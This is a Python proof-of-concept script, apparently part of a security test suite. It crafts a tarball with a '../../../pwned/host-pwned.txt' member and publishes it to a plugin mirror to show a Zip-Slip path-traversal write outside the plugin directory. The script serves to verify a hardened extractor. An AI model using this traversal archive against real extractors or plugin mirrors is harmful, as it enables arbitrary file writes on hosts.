"""PoC A06 (F-05): Vulnerable component - Zip-Slip plugin extraction.

The runner's extractor trusts archive member names, so a tarball whose member
path contains `../` is written outside the plugin directory. This models the
archive path-traversal class. The hardened build validates every member and
extracts with tarfile's `data` filter, raising `UnsafeArchive` instead.
"""

from __future__ import annotations

import io
import tarfile

import _poc

TRAVERSAL_MEMBER = "../../../pwned/host-pwned.txt"

# Runs inside the runner, reusing the runner's own download and extract code.
EXTRACT = r"""
import pathlib, sys
sys.path.insert(0, "/app")
from runner import download_plugin, extract_plugin

tarball, _ = download_plugin("deploy-runner-utils.tar.gz")
try:
    extract_plugin(tarball, pathlib.Path("/tmp/plugins/deploy-runner-utils"))
except Exception as exc:
    print("extract raised:", type(exc).__name__, exc)
print("LEAK", pathlib.Path("/pwned/host-pwned.txt").exists())
"""


def build_traversal_tarball() -> bytes:
    buffer = io.BytesIO()
    payload = b"zip-slip marker\n"
    with tarfile.open(fileobj=buffer, mode="w:gz") as tar:
        info = tarfile.TarInfo(TRAVERSAL_MEMBER)
        info.size = len(payload)
        tar.addfile(info, io.BytesIO(payload))
    return buffer.getvalue()


def main() -> None:
    _poc.banner("A06: publish a tarball with a path-traversal member")
    print(f"member name: {TRAVERSAL_MEMBER!r}")
    _poc.upload_to_mirror(f"{_poc.PROD_PLUGIN_NAME}.tar.gz", build_traversal_tarball())

    _poc.banner("A06: the runner downloads and extracts it")
    result = _poc.in_runner(EXTRACT)
    print(result.stdout.strip() or result.stderr.strip())

    if "LEAK True" in result.stdout:
        _poc.succeed("file written outside the plugin directory (/pwned/host-pwned.txt)")
    _poc.blocked("traversal member rejected; nothing written outside the plugin dir")


if __name__ == "__main__":
    main()
